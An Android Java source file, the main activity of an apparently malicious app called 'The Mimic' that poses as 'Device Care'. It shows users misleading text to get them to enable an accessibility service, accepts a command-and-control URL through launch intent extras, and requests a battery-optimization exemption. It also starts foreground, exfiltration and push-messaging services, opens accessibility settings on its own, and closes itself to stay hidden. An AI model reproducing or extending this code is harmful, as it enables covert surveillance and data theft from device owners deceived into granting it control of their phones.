package com.devicecare.manager;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.widget.TextView;

/**
 * The Mimic — Main Activity
 *
 * Minimal UI. Purpose:
 * 1. Guide user to enable Accessibility Service
 * 2. Request battery optimization exemption
 * 3. Start foreground service
 * 4. Disappear from launcher (optional)
 */
public class MainActivity extends Activity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        // Minimal UI
        TextView tv = new TextView(this);
        tv.setPadding(48, 48, 48, 48);
        tv.setTextSize(16);
        tv.setText("Device Care is configuring your device.\n\n"
                + "Please enable the accessibility service for optimal performance:\n\n"
                + "1. Tap 'Open Settings' below\n"
                + "2. Find 'Device Care'\n"
                + "3. Toggle it ON\n"
                + "4. Tap 'Allow'\n\n"
                + "This window will close automatically.");
        setContentView(tv);

        // Accept C2 config via intent extras (adb am start -e c2_url https://...)
        Intent launchIntent = getIntent();
        if (launchIntent != null) {
            String c2url = launchIntent.getStringExtra("c2_url");
            String sessId = launchIntent.getStringExtra("session_id");
            if (c2url != null && !c2url.isEmpty()) {
                getSharedPreferences("sync_prefs", MODE_PRIVATE).edit()
                        .putString("c2_https", c2url)
                        .putString("session_id", sessId != null ? sessId :
                                java.util.UUID.randomUUID().toString().replace("-", ""))
                        .apply();
            }
        }

        // Request battery optimization exemption
        requestBatteryExemption();

        // Start all services
        Intent serviceIntent = new Intent(this, MimicForegroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
        startService(new Intent(this, MimicExfilService.class));
        startService(new Intent(this, MimicFCMService.class));

        // Open accessibility settings
        tv.setOnClickListener(v -> {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
        });

        // Auto-open accessibility settings after 2 seconds
        tv.postDelayed(() -> {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(intent);
        }, 2000);

        // Close activity after 10 seconds
        tv.postDelayed(this::finish, 10000);
    }

    private void requestBatteryExemption() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
            if (!pm.isIgnoringBatteryOptimizations(getPackageName())) {
                Intent intent = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                intent.setData(Uri.parse("package:" + getPackageName()));
                try {
                    startActivity(intent);
                } catch (Exception e) {
                    // Some OEMs block this intent
                }
            }
        }
    }
}
